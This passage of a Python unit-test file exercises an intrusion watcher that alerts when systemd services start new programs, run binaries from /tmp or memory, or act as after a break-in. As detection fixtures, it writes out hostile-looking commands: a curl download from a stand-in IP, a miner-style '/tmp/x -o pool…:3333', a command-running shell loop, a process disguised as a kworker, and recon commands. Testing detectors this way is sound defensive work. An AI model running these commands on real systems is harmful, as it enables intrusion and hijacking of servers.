        self.ran(510, 150, "/usr/bin/later1")
        self.tick(200)
        self.ran(511, 150, "/usr/bin/later2")
        self.lab.clock.t = sent + 599
        self.w.tick()
        self.assertEqual(self.lab.notices(), [])
        self.tick(1)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["text"].split("\n")[:3], [
            "The service web.service started programs it never started before:", "- /usr/bin/later1", "- /usr/bin/later2"])
        # another unit does not wait for this one
        self.ran(520, 3, "/usr/bin/other", cgroup="/system.slice/cron.service")
        self.ticks(20)
        self.assertIn("The service cron.service started a program", self.lab.texts()[0])
        # and a program that comes shortly before the 10 minutes are over still gets its 20 s
        self.lab.clock.t = sent + 600 + 595
        self.ran(530, 150, "/usr/bin/late3")
        self.ticks(19)
        self.assertEqual(self.lab.notices(), [])
        self.tick(1)
        self.assertIn("- /usr/bin/late3", self.lab.texts()[0])

    def test_eight_are_listed(self):
        """a message lists at most 8 programs and says how many more"""
        for n in range(11):
            self.ran(600 + n, 150, "/usr/bin/tool%02d" % n)
        self.ticks(20)
        lines = self.lab.texts()[0].split("\n")
        self.assertEqual(lines[1:11], ["- /usr/bin/tool%02d" % n for n in range(8)] + ["... and 3 more", "started by: job.sh"])
        self.assertEqual(len(self.known()["units"]["web.service"]), 12)       # the job script and these 11: all are known now

    def test_updaters_and_units_the_owner_left_out(self):
        """an updater's new program is not said (and not kept); a unit in ignore_units is out of alert 1 completely"""
        self.ran(700, 3, "/usr/bin/apt-get", cgroup="/system.slice/apt-daily-upgrade.service")
        self.ran(701, 3, "/usr/lib/snapd/snap-seccomp", cgroup="/system.slice/snapd.service")
        self.ran(702, 3, "/usr/bin/python3.12", cgroup="/system.slice/auto-sec-alert.service")
        self.ticks(130)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(sorted(self.known()["units"]), ["web.service"])
        self.lab.write("/etc/auto-sec/breakin.conf", "[breakin]\nignore_units = ci-*.service backup.service\n")
        self.restart()
        self.lab.listen(7000)
        self.lab.proc(710, cgroup="/system.slice/ci-runner.service", exe="/usr/bin/node", ppid=1, fds=["socket:[7000]"])
        self.ran(711, 710, "/usr/bin/dash", ["sh", "-c", "id"], cgroup="/system.slice/ci-runner.service")
        self.ran(712, 710, "/tmp/build/step.sh", cgroup="/system.slice/ci-runner.service")
        self.ran(713, 710, "/usr/bin/make", cgroup="/system.slice/ci-runner.service")
        for n, name in enumerate(("id", "whoami", "uname", "ps", "ss", "who")):
            self.ran(720 + n, 711, "/usr/bin/" + name, cgroup="/system.slice/ci-runner.service")
        self.ran(730, 3, "/usr/bin/rsync", cgroup="/system.slice/backup.service")
        self.ticks(130)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(sorted(self.known()["units"]), ["web.service"])
        self.assertEqual(self.w.judge.count["ignored"], 10)
        # a name that only looks alike is judged as always
        self.ran(740, 3, "/usr/bin/rsync", cgroup="/system.slice/backup2.service")
        self.ticks(20)
        self.assertIn("The service backup2.service started a program", self.lab.texts()[0])

    def test_the_limits_of_what_is_kept(self):
        """at most 2000 programs for one unit and 50000 pairs in all: more are counted, not kept, not said, and status says so"""
        old = mod.KNOWN_PER_UNIT, mod.KNOWN_MOST
        self.addCleanup(lambda: (setattr(mod, "KNOWN_PER_UNIT", old[0]), setattr(mod, "KNOWN_MOST", old[1])))
        mod.KNOWN_PER_UNIT = 6
        for n in range(8):                                 # web.service has 1 already (the job script): 5 more fit
            self.ran(800 + n, 150, "/usr/bin/many%d" % n)
        self.ticks(20)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].count("\n- "), 5)
        self.assertEqual(len(self.known()["units"]["web.service"]), 6)
        self.assertEqual(self.w.judge.known.full, 3)
        for n in range(8):                                 # the same ones again: each is counted once
            self.ran(820 + n, 150, "/usr/bin/many%d" % n)
        self.assertEqual(self.w.judge.known.full, 3)
        problems = self.w.status()["problems"]
        self.assertEqual(problems, ["the list of known programs is full (6 programs of 1 services): 3 new pair(s) were not stored"])
        mod.KNOWN_PER_UNIT, mod.KNOWN_MOST = 2000, 8
        self.ran(830, 3, "/usr/bin/a", cgroup="/system.slice/one.service")
        self.ran(831, 3, "/usr/bin/b", cgroup="/system.slice/two.service")
        self.ran(832, 3, "/usr/bin/c", cgroup="/system.slice/three.service")
        self.ticks(700)
        self.assertEqual(self.w.judge.known.pairs, 8)
        self.assertEqual(sum(len(v) for v in self.known()["units"].values()), 8)
        self.assertEqual(self.lab.texts()[0].split("\n")[0], "The service one.service started a program it never started before:")
        # a dangerous sign is said all the same, and once
        self.ran(840, 150, "/tmp/full")
        self.ran(841, 150, "/tmp/full")
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertIn("ran a program from /tmp", got[0])
        self.ticks(3600)
        self.assertEqual(self.w.status()["problems"], [])  # nothing more came: it is not said for ever
        # a file that holds more than the limits (another version wrote it?) is cut when it is read
        self.w.stop()
        mod.KNOWN_MOST = 5
        self.assertEqual(mod.Learned().pairs, 5)

    def test_a_killed_watcher_loses_nothing_and_says_nothing_twice(self):
        """a program that still waits for its message is on the disk within a second: a watcher that is killed says it after its restart, once"""
        self.ran(201, 150, "/usr/bin/id", ["id", "-u"])
        self.tick(1)
        waiting = self.known()["waiting"]
        self.assertEqual([(b["unit"], b["kind"], b["items"]) for b in waiting], [("web.service", "new", ["id -u"])])
        self.restart(stop=False)                           # killed: no stop, no last save
        self.ticks(25)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:2], ["The service web.service started a program it never started before:", "- id -u"])
        self.assertEqual(self.known()["waiting"], [])
        self.restart(stop=False)
        self.ticks(700)
        self.assertEqual(self.lab.notices(), [])
        # odd things in that list of a known.json do not stop the next start
        data = self.known()
        data["waiting"] = [5, {"unit": 7}, {"unit": "x.service", "kind": "odd", "place": "", "items": ["a"]},
                           {"unit": "x.service", "kind": "new", "place": "", "items": "abc"},
                           {"unit": "x.service", "kind": "b", "place": "", "items": ["sh -c id", 9], "by": "node", "what": 3,
                            "first": "soon", "last": None, "more": "many"}]
        self.lab.write("/var/lib/auto-sec/breakin/known.json", json.dumps(data))
        self.restart(stop=False)
        self.ticks(3)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:2], ["The service x.service started a command line and a download tool:", "- sh -c id"])

    def test_a_stop_says_what_still_waits(self):
        """the service is stopped while a program waits for its message: the message goes out at the stop"""
        self.ran(201, 150, "/usr/bin/id")
        self.tick(1)
        self.w.stop()
        self.assertEqual(len(self.lab.notices()), 1)
        self.assertEqual(self.known()["waiting"], [])
        self.w = self.watcher()
        self.ticks(30)
        self.assertEqual(self.lab.notices(), [])


class TestBoot(WithWatcher):
    """The first 10 minutes after a boot: a server starts things then that it starts at no other time."""
    STAT = ("cpu  10 0 20 300 1 0 2 0 0 0\ncpu0 10 0 20 300 1 0 2 0 0 0\nintr 12345 9 0 0\nctxt 777\nbtime %d\n"
            "processes 4242\nprocs_running 1\n")
    HEAD = ("The server started again (a boot at %s). In its first 10 minutes services started %d program(s) that auto_sec "
            "had not seen at a boot before:")
    TAIL = ["A server starts things at a boot that it starts at no other time: auto_sec sends no alert for these, and will not "
            "name them again after later boots.",
            "Read the list once. If a line looks strange, or the server should not have started again, look at the server."]

    def boot(self, ago=30, stop=True):
        """The server started `ago` seconds ago (the kernel's own number in /proc/stat), and a new watcher starts."""
        self.lab.write("/proc/stat", self.STAT % (self.lab.clock.t - ago))
        self.restart(stop)
        return self.lab.clock.t - ago

    def at(self, t):
        self.lab.clock.t = t
        self.w.tick()

    def test_what_a_boot_starts_is_told_in_one_note(self):
        """after the learning time: what services start in the first 10 minutes after a boot is not "new"; one note tells it when they are over"""
        self.ran(200, 100, "/srv/app/worker")              # (learned)
        self.arm()
        btime = self.boot(ago=30)
        self.ran(300, 1, "/usr/lib/cloud-init/boot-hook", cgroup="/system.slice/cloud-final.service")
        self.ran(301, 1, "/usr/sbin/fsck.ext4", cgroup="/system.slice/systemd-fsck-root.service")
        self.ran(302, 100, "/srv/app/migrate")
        self.ran(303, 100, "/srv/app/warm-cache")
        self.ran(304, 100, "/srv/app/migrate")             # (the same once more: one program)
        self.at(btime + 599)
        self.assertEqual(self.lab.notices(), [])
        self.tick(1)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual((got[0]["tag"], got[0]["ts"]), ("info", "%d" % (btime + 600)))
        self.assertEqual(got[0]["text"].split("\n"), [
            self.HEAD % (mod.both_times(btime), 4),
            "- cloud-final.service: /usr/lib/cloud-init/boot-hook",
            "- systemd-fsck-root.service: /usr/sbin/fsck.ext4",
            "- web.service: /srv/app/migrate, /srv/app/warm-cache"] + self.TAIL)
        self.assertEqual(got[0]["short"], time.strftime("%H:%M UTC", time.gmtime(btime + 600))
                         + " after a boot: 4 new program(s) at start-up, now known for boots")
        known = self.known()
        self.assertEqual({unit: sorted(progs) for unit, progs in known["boot"].items()}, {
            "cloud-final.service": ["/usr/lib/cloud-init/boot-hook"], "systemd-fsck-root.service": ["/usr/sbin/fsck.ext4"],
            "web.service": ["/srv/app/migrate", "/srv/app/warm-cache"]})
        self.assertEqual(known["boot_new"], {"t": 0, "count": 0, "pairs": []})
        self.assertEqual(list(known["units"]), ["web.service"])            # not one of them is a known program of its service
        self.assertNotIn("/srv/app/migrate", known["units"]["web.service"])
        self.assertEqual((self.w.status()["counts"]["boot_new"], self.w.status()["counts"]["new"]), (4, 0))
        self.ticks(700)
        self.assertEqual(self.lab.notices(), [])           # one note, once
        # at any other time the same program is new
        self.ran(310, 100, "/srv/app/migrate")
        self.ticks(20)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:2], ["The service web.service started a program it never started before:",
                                                  "- /srv/app/migrate"])
        # the next boot: what the last one started is silent, and there is nothing to tell
        self.tick(86400)
        btime = self.boot(ago=5)
        self.ran(400, 1, "/usr/lib/cloud-init/boot-hook", cgroup="/system.slice/cloud-final.service")
        self.ran(401, 100, "/srv/app/warm-cache")
        self.ran(402, 100, "/srv/app/migrate")
        self.at(btime + 700)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.w.status()["counts"]["boot_new"], 0)
        # a boot that starts one thing more
        self.tick(86400)
        btime = self.boot(ago=5)
        self.ran(500, 1, "/usr/lib/cloud-init/boot-hook", cgroup="/system.slice/cloud-final.service")
        self.ran(501, 1, "/usr/sbin/e2scrub_reap", cgroup="/system.slice/e2scrub_reap.service")
        self.at(btime + 600)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["text"].split("\n"), [self.HEAD % (mod.both_times(btime), 1),
                                                      "- e2scrub_reap.service: /usr/sbin/e2scrub_reap"] + self.TAIL)
        self.assertTrue(got[0]["short"].endswith(" after a boot: 1 new program(s) at start-up, now known for boots"), got[0]["short"])
        self.assertEqual((mod.BOOT_QUIET, mod.BOOT_QUIET_TEST), (600, 0))

    def test_dangerous_signs_are_never_held_back(self):
        """in the first 10 minutes after a boot the dangerous signs are said as always"""
        self.shell(150, command="while read c; do $c; done")     # (during the learning time: the sign, said once)
        self.ticks(2)
        self.assertEqual(len(self.lab.notices()), 1)
        self.arm()
        btime = self.boot(ago=10)
        self.ran(300, 100, "/tmp/.x/miner")
        self.ran(301, 100, "/usr/bin/curl", ["curl", "-s", "http://203.0.113.9/x"])
        self.ticks(2)
        self.assertEqual(sorted(t.split("\n")[0] for t in self.lab.texts()), [
            "The service web.service ran a program from /tmp:", "The service web.service started a download tool:"])
        for n, (prog, argv) in enumerate(TestSignC.LOOK):
            self.ran(310 + n, 150, prog, argv)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[0], "The service web.service is looking around:")
        # the programs themselves are things this boot started: in the note, every one by its name
        self.at(btime + 600)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n"), [self.HEAD % (mod.both_times(btime), 5),
                                              "- web.service: /usr/bin/id, /usr/bin/whoami, /usr/bin/uname, /usr/bin/cat, /usr/bin/ps"]
                         + self.TAIL)
        self.assertEqual(sorted(self.known()["units"]["web.service"]), ["/tmp/.x/miner", "/usr/bin/curl", "/usr/bin/dash"])

    def test_while_learning_a_boot_changes_nothing(self):
        """during the learning time what a boot starts is learned like everything else"""
        self.boot(ago=10)
        self.ran(300, 1, "/usr/sbin/fsck.ext4", cgroup="/system.slice/systemd-fsck-root.service")
        self.ticks(700)
        self.assertEqual(self.lab.notices(), [])
        known = self.known()
        self.assertEqual(list(known["units"]["systemd-fsck-root.service"]), ["/usr/sbin/fsck.ext4"])
        self.assertEqual((known["boot"], known["boot_new"]["count"]), ({}, 0))

    def test_a_watcher_that_starts_again(self):
        """inside the 10 minutes it goes on with them (the boot is the same one); a start at any other time opens no such time"""
        self.arm()
        btime = self.boot(ago=20)
        self.ran(300, 100, "/srv/app/migrate")
        self.tick(1)
        self.ran(301, 100, "/srv/app/warm-cache")
        self.tick(1)                                       # (each is on the disk within a second)
        self.restart(stop=False)                           # killed
        self.assertEqual(self.w.judge.known.boot_new, {"t": btime, "count": 2, "pairs": [
            ["web.service", "/srv/app/migrate"], ["web.service", "/srv/app/warm-cache"]]})
        self.ran(302, 100, "/srv/app/migrate")
        self.ran(303, 100, "/srv/app/third")
        self.tick(100)
        self.restart()                                     # stopped and started
        self.at(btime + 599)
        self.assertEqual(self.lab.notices(), [])
        self.tick(1)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:2], [self.HEAD % (mod.both_times(btime), 3),
                                                  "- web.service: /srv/app/migrate, /srv/app/warm-cache, /srv/app/third"])
        # long after the boot: a watcher that starts again says what is new, as always
        self.tick(3600)
        self.restart()
        self.ran(310, 100, "/srv/app/other")
        self.ticks(20)
        self.assertEqual(self.lab.texts()[0].split("\n")[:2], ["The service web.service started a program it never started before:",
                                                               "- /srv/app/other"])
        self.assertEqual(self.known()["boot_new"]["count"], 0)

    def test_two_boots_shortly_after_each_other(self):
        """the server starts again before the note of the last boot went out: that note still comes, and each boot has its own"""
        self.arm()
        first = self.boot(ago=30)
        self.ran(300, 100, "/srv/app/migrate")
        self.tick(120)
        second = self.boot(ago=20)
        got = self.lab.texts()                             # (told when the watcher starts after the next boot)
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:2], [self.HEAD % (mod.both_times(first), 1), "- web.service: /srv/app/migrate"])
        self.ran(301, 100, "/srv/app/migrate")             # known for boots by now
        self.ran(302, 100, "/srv/app/warm-cache")
        self.at(second + 599)
        self.assertEqual(self.lab.notices(), [])
        self.at(second + 600)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:2], [self.HEAD % (mod.both_times(second), 1), "- web.service: /srv/app/warm-cache"])
        # no second boot: the note of a boot goes out when its 10 minutes are over, whatever happens then
        third = self.boot(ago=1)
        self.ran(303, 100, "/srv/app/third")
        self.at(third + 300)
        self.restart()
        self.at(third + 600)
        self.assertEqual(self.lab.texts()[0].split("\n")[1], "- web.service: /srv/app/third")

    def test_no_such_time_in_test_mode(self):
        """test_mode = true (auto_sec's own live test restarts the server's services at will): no quiet time after a boot"""
        self.lab.write("/etc/auto-sec/breakin.conf", "[breakin]\nlearning_days = 7\ntest_mode = true\n")
        self.arm()
        self.boot(ago=10)
        self.ran(300, 100, "/srv/app/migrate")
        self.ticks(20)
        self.assertEqual(self.lab.texts()[0].split("\n")[:2], ["The service web.service started a program it never started before:",
                                                               "- /srv/app/migrate"])
        self.assertEqual(self.known()["boot"], {})

    def test_the_boot_time(self):
        """the kernel's boot time: the btime line of /proc/stat; a file that is not there or says something odd means "not known", and then there is no quiet time"""
        self.assertEqual(mod.boot_time(), 0)
        self.lab.write("/proc/stat", self.STAT % 1794999000)
        self.assertEqual(mod.boot_time(), 1794999000)
        for odd in ("btime\n", "btime x\n", "btime -5\n", "btime 123456789012345\n", "cpu 1 2\nxbtime 5\n", "", "\xff\xfe btime 5\n"):
            self.lab.write("/proc/stat", odd)
            self.assertEqual(mod.boot_time(), 0, odd)
        self.arm()
        self.restart()
        self.assertEqual(self.w.judge.btime, 0)
        self.ran(300, 100, "/srv/app/migrate")
        self.ticks(20)
        self.assertEqual(len(self.lab.notices()), 1)
        # a boot time in the future (the clock was set back since): no quiet time either
        self.boot(ago=-50)
        self.ran(301, 100, "/srv/app/other")
        self.ticks(700)
        self.assertIn("- /srv/app/other", self.lab.texts()[0])

    def test_the_note_names_every_program(self):
        """the note names EVERY program a boot added (one that is only counted could hide behind the others), in as many messages as that takes; what finds no room is not kept"""
        self.arm()
        btime = self.boot(ago=1)
        for u in range(14):
            for p in range(6):
                self.ran(1000 + 10 * u + p, 1, "/usr/lib/boot/unit%02d/tool%d" % (u, p), cgroup="/system.slice/boot%02d.service" % u)
        self.at(btime + 600)
        got = self.lab.notices()
        want = ["- boot%02d.service: %s" % (u, ", ".join("/usr/lib/boot/unit%02d/tool%d" % (u, p) for p in range(6))) for u in range(14)]
        self.assertEqual(len(got), 2)
        self.assertEqual(got[0]["text"].split("\n"), [self.HEAD % (mod.both_times(btime), 84)] + want[:12])
        self.assertEqual(got[1]["text"].split("\n"),
                         ["The list of the boot at %s goes on (part 2 of 2):" % mod.both_times(btime)] + want[12:] + self.TAIL)
        self.assertTrue(got[0]["short"].endswith(" after a boot: 84 new program(s) at start-up, now known for boots"))
        self.assertTrue(got[1]["short"].endswith(" after a boot: the list of new programs, part 2 of 2"), got[1]["short"])
        self.assertEqual(sum(len(v) for v in self.known()["boot"].values()), 84)
        # long names: more messages (Lab.notices() checks the sender's limits of every notice)
        self.tick(86400)
        btime = self.boot(ago=1)
        for u in range(12):
            for p in range(5):
                self.ran(3000 + 10 * u + p, 1, "/opt/%s/%d-%d" % ("p" * 300, u, p), cgroup="/system.slice/%s%02d.service" % ("u" * 150, u))
        self.at(btime + 600)
        got = self.lab.notices()
        self.assertTrue(len(got) > 2, len(got))
        shown = [x for note in got for x in note["text"].split("\n") if x.startswith("- ")]
        self.assertTrue(all(len(x) <= 2 + 80 + 2 + 300 + 80 for x in shown), max(len(x) for x in shown))
        self.assertEqual(sum(x.count("/opt/") for x in shown), 60)
        self.assertEqual([note["text"].split("\n")[-2:] == self.TAIL for note in got], [False] * (len(got) - 1) + [True])
        # more than 200 in one boot: the first 200 are named and kept; the rest is counted (once), NOT kept, and so
        # new again, and named, at the next boot
        self.tick(86400)
        btime = self.boot(ago=1)
        for u in range(5):
            cgroup = "/system.slice/many%d.service" % u
            self.lab.proc(5000 + u, cgroup=cgroup, exe="/usr/local/bin/many", ppid=1)
            for again in range(2):
                for p in range(50):
                    self.ran(6000 + 1000 * again + 100 * u + p, 5000 + u, "/usr/lib/many/%d/tool%02d" % (u, p), cgroup=cgroup, alive=False)
        new = self.w.judge.known.boot_new
        self.assertEqual((new["count"], len(new["pairs"]), mod.BOOT_LISTED), (250, 200, 200))
        self.at(btime + 600)
        got = self.lab.texts()
        named = [x for text in got for x in text.split("\n") if x.startswith("- ")]
        self.assertEqual(sum(x.count("/usr/lib/many/") for x in named), 200)
        self.assertEqual(got[0].split("\n")[0], self.HEAD % (mod.both_times(btime), 250))
        self.assertEqual(got[-1].split("\n")[-3:],
                         ["50 more are not named here. auto_sec did not keep them: they are named after the next boot."] + self.TAIL)
        boot = self.known()["boot"]
        self.assertEqual([("many%d.service" % u) in boot for u in range(5)], [True, True, True, True, False])
        self.assertEqual(len(boot["many3.service"]), 50)
        self.tick(86400)
        btime = self.boot(ago=1)
        self.lab.proc(5004, cgroup="/system.slice/many4.service", exe="/usr/local/bin/many", ppid=1)
        for p in range(50):
            self.ran(8000 + p, 5004, "/usr/lib/many/4/tool%02d" % p, cgroup="/system.slice/many4.service", alive=False)
        self.at(btime + 600)
        got = self.lab.texts()
        self.assertEqual(got[0].split("\n")[0], self.HEAD % (mod.both_times(btime), 50))
        self.assertEqual(sum(x.count("/usr/lib/many/4/") for text in got for x in text.split("\n") if x.startswith("- ")), 50)
        self.assertEqual(len(self.known()["boot"]["many4.service"]), 50)

    def test_a_list_that_is_full(self):
        """the list of what boots start has the limits of the list of known programs; a program that finds no room is told at every boot"""
        old = mod.KNOWN_PER_UNIT
        self.addCleanup(setattr, mod, "KNOWN_PER_UNIT", old)
        self.arm()
        mod.KNOWN_PER_UNIT = 3
        for boot in range(2):
            btime = self.boot(ago=1)
            for again in range(2):
                for p in range(5):
                    self.ran(1000 + 100 * boot + 10 * again + p, 1, "/usr/lib/full/tool%d" % p, cgroup="/system.slice/full.service")
            self.at(btime + 600)
            got = self.lab.texts()
            self.assertEqual(len(got), 1)
            self.assertEqual(got[0].split("\n")[:3], [
                [self.HEAD % (mod.both_times(btime), 5),
                 "- full.service: " + ", ".join("/usr/lib/full/tool%d" % p for p in range(5)), self.TAIL[0]],
                [self.HEAD % (mod.both_times(btime), 2), "- full.service: /usr/lib/full/tool3, /usr/lib/full/tool4", self.TAIL[0]]][boot])
            self.assertEqual(sorted(self.known()["boot"]["full.service"]), ["/usr/lib/full/tool%d" % p for p in range(3)])
            self.tick(86400)
        # what known.json says about boots is never trusted
        self.w.stop()
        data = self.known()
        for odd in (7, "x", [1, 2], {"u.service": 5, "w.service": {}, "v.service": {"/x": "soon", "": 2}}):
            data["boot"] = odd
            data["boot_new"] = {"t": "x", "count": "many", "pairs": [5, ["a"], ["u.service", 7], ["u.service", "/x"], ["", "/y"]]}
            self.lab.write("/var/lib/auto-sec/breakin/known.json", json.dumps(data))
            learned = mod.Learned()
            self.assertEqual(learned.boot, {"v.service": {"/x": 0}} if isinstance(odd, dict) else {})
            self.assertEqual(learned.boot_new, {"t": 0, "count": 1, "pairs": [["u.service", "/x"]]})
        data["boot_new"] = [1]
        self.lab.write("/var/lib/auto-sec/breakin/known.json", json.dumps(data))
        self.assertEqual(mod.Learned().boot_new, {"t": 0, "count": 0, "pairs": []})


class TestSignA(WithWatcher):
    def test_a_program_from_tmp(self):
        """a service runs a program from /tmp: said at once, also during the learning time; the pair is then known"""
        self.shell(200, command="/tmp/x -o pool.example.com:3333")
        self.ticks(5)
        self.assertEqual(len(self.lab.texts()), 1)         # (the command line itself: sign b, see below)
        t = self.lab.clock.t
        self.ran(201, 200, "/tmp/x", ["/tmp/x", "-o", "pool.example.com:3333"])
        self.tick(1)
        self.assertEqual(self.lab.notices(), [])           # two seconds, so that what belongs together is one message
        self.tick(1)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["tag"], "exec")
        self.assertEqual(got[0]["text"].split("\n"), [
            "The service web.service ran a program from /tmp:",
            "- /tmp/x -o pool.example.com:3333",
            "started by: dash",
            "time: " + mod.both_times(t),
            "Programs do not normally run from there. If this was not you, look at the server now."])
        self.assertEqual(got[0]["short"], time.strftime("%H:%M UTC", time.gmtime(t)) + " break-in sign: web.service ran x from /tmp")
        self.assertEqual(self.known()["units"]["web.service"]["/tmp/x"], t)
        self.ran(202, 200, "/tmp/x", ["/tmp/x"])
        self.ticks(5)
        self.restart(stop=False)
        self.ran(203, 200, "/tmp/x", ["/tmp/x"])
        self.ticks(5)
        self.assertEqual(self.lab.notices(), [])

    def test_every_volatile_place_and_memory(self):
        """/var/tmp, /dev/shm, /run/user, a service's own /tmp, and a program on no disk; other folders are not a sign"""
        for n, (prog, head) in enumerate((
                ("/var/tmp/.hidden/kw", "The service web.service ran a program from /var/tmp:"),
                ("/dev/shm/kworker", "The service web.service ran a program from /dev/shm:"),
                ("/run/user/1000/x", "The service web.service ran a program from /run/user:"),
                ("/tmp/systemd-private-0f3a-web.service-Xy12ab/tmp/payload", "The service web.service ran a program from /tmp:"))):
            self.ran(300 + n, 100, prog)
            self.ticks(2)
            got = self.lab.texts()
            self.assertEqual(len(got), 1, prog)
            self.assertEqual(got[0].split("\n")[:2], [head, "- " + prog])
        # from memory: only the loader was opened, and the kernel names the program memfd
        self.lab.proc(310, cgroup=WEB, exe="/memfd:lab (deleted)", argv=["labmem"], ppid=100)
        for ev in (("fork", 100, 310), ("open", 310, LD), ("exec", 310)):
            self.w.feed(ev)
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual(got[0]["text"].split("\n"), [
            "The service web.service ran a program that is on no disk (from memory):",
            "- labmem",
            "started by: node",
            "time: " + mod.both_times(self.lab.clock.t - 2),
            "Programs do not normally run from there. If this was not you, look at the server now."])
        self.assertTrue(got[0]["short"].endswith(" break-in sign: web.service ran labmem from memory"))
        self.assertIn("memory:lab", self.known()["units"]["web.service"])
        # not a sign: a file that a package update replaced in the moment it was started, and folders that only look alike
        self.lab.proc(320, cgroup=WEB, exe="/usr/bin/foo (deleted)", ppid=100)
        for ev in (("fork", 100, 320), ("open", 320, LD), ("exec", 320)):
            self.w.feed(ev)
        self.ran(321, 100, "/tmpx/y")
        self.ran(322, 100, "/var/tmpfiles/y")
        self.ran(323, 100, "/srv/tmp/y")
        self.ran(324, 100, "/run/users/y")
        self.ticks(5)
        self.assertEqual(self.lab.notices(), [])

    def test_a_program_from_tmp_cannot_hide_its_name(self):
        """said also when a failed exec left another name before it, when it only runs a script from elsewhere, and when its command line lies"""
        self.lab.proc(900, cgroup=WEB, exe="/tmp/.x", argv=["[kworker/0:1]"], ppid=100)
        for ev in (("fork", 100, 900), ("open", 900, "/var/www/uploads/decoy"), ("open", 900, "/tmp/.x"), ("open", 900, LD), ("exec", 900)):
            self.w.feed(ev)
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["text"].split("\n")[:2], ["The service web.service ran a program from /tmp:",
                                                         "- [kworker/0:1] (file: /tmp/.x)"])
        self.assertTrue(got[0]["short"].endswith(" break-in sign: web.service ran .x from /tmp"))
        self.assertIn("/tmp/.x", self.known()["units"]["web.service"])
        # a shell of their own in /dev/shm that runs a script of the app
        self.lab.proc(901, cgroup=WEB, exe="/dev/shm/sh", argv=["/dev/shm/sh", "/srv/app/job.sh"], ppid=100)
        for ev in (("fork", 100, 901), ("open", 901, "/srv/app/job.sh"), ("open", 901, "/dev/shm/sh"), ("exec", 901)):
            self.w.feed(ev)
        self.ticks(2)
        self.assertEqual(self.lab.texts()[0].split("\n")[:2], ["The service web.service ran a program from /dev/shm:",
                                                              "- /dev/shm/sh /srv/app/job.sh"])
        self.assertIn("/dev/shm/sh", self.known()["units"]["web.service"])
        # a program outside the system's folders whose command line names something else: the file is added
        self.arm()
        self.ran(910, 100, "/srv/app/.cache/x", ["nginx: worker process"])
        self.ran(911, 100, "/srv/app/bin/report", ["report", "--daily"])
        self.ran(912, 100, "/usr/bin/python3.12", ["python3", "manage.py", "migrate"])
        self.ran(913, 100, "/opt/tools/helper", ["/bin/sh", "/opt/tools/helper", "run"], opens=["/opt/tools/helper", "/usr/bin/dash", LD])
        self.ticks(20)
        got = self.lab.notices()
        self.assertEqual(got[0]["text"].split("\n")[:2], ["The service web.service started a command line:",
                                                         "- /bin/sh /opt/tools/helper ***"])     # a script that a shell runs
        self.assertEqual(got[1]["text"].split("\n")[1:4], ['- "***" (file: /srv/app/.cache/x)', "- report --daily",
                                                          "- python3 manage.py ***"])
        self.assertTrue(got[1]["short"].endswith(" new: web.service started x, report, python3"))

    def test_a_file_from_tmp_that_is_read_not_started(self):
        """sh /tmp/x.sh, python3 /var/tmp/x.py, the loader with a program: the file is not opened to run, the command line gives it away"""
        self.lab.proc(1004, cwd="/dev/shm")
        self.lab.proc(1010, cwd="/run/user/7 (deleted)")
        cases = (
            (1001, "/usr/bin/dash", ["sh", "/tmp/x.sh"], "/tmp", "/tmp/x.sh"),
            (1002, "/usr/bin/bash", ["bash", "-x", "/dev/shm/a"], "/dev/shm", "/dev/shm/a"),
            (1003, "/usr/bin/python3.12", ["python3", "-u", "/var/tmp/x.py"], "/var/tmp", "/var/tmp/x.py"),
            (1004, "/usr/bin/dash", ["sh", "y.sh"], "/dev/shm", "/dev/shm/y.sh"),                   # cd /dev/shm && sh y.sh
            (1005, "/usr/bin/php8.3", ["php", "-d", "display_errors=1", "-n", "-f", "/tmp/x.php"], "/tmp", "/tmp/x.php"),
            (1006, "/usr/bin/busybox", ["busybox", "sh", "/run/user/1000/b.sh"], "/run/user", "/run/user/1000/b.sh"),
            (1007, "/usr/bin/dash", ["sh", "-eu", "--", "//dev/shm/./z.sh"], "/dev/shm", "/dev/shm/z.sh"),
            (1008, "/usr/bin/python3.12", ["python3", "-I", "/var/tmp/i.py"], "/var/tmp", "/var/tmp/i.py"),    # -I takes no value
            (1009, "/usr/bin/gawk", ["awk", "-v", "x=1", "-f", "/tmp/p.awk", "/etc/passwd"], "/tmp", "/tmp/p.awk"),
            (1010, "/usr/bin/perl5.38.2", ["perl", "-w", "-I", "/srv/lib", "../8/w.pl"], "/run/user", "/run/user/8/w.pl"))
        for pid, prog, argv, place, where in cases:
            self.ran(pid, 100, prog, argv)
            self.ticks(2)
            got = self.lab.notices()
            self.assertEqual(len(got), 1, argv)
            # the line is the command, through the rule that hides passwords (no "(file: ...)": the command names it)
            self.assertEqual(got[0]["text"].split("\n")[:2], ["The service web.service ran a program from %s:" % place,
                                                             "- " + mod.show_ascii(argv)], argv)
            self.assertIn(where, self.known()["units"]["web.service"])
        self.assertTrue(got[0]["short"].endswith(" break-in sign: web.service ran w.pl from /run/user"), got[0]["short"])
        self.assertEqual([mod.show_ascii(c[2]) for c in cases[:3]], ["sh /tmp/x.sh", "bash -x /dev/shm/a", "python3 -u /var/tmp/x.py"])
        # the loader, started as a program with the real one as its argument
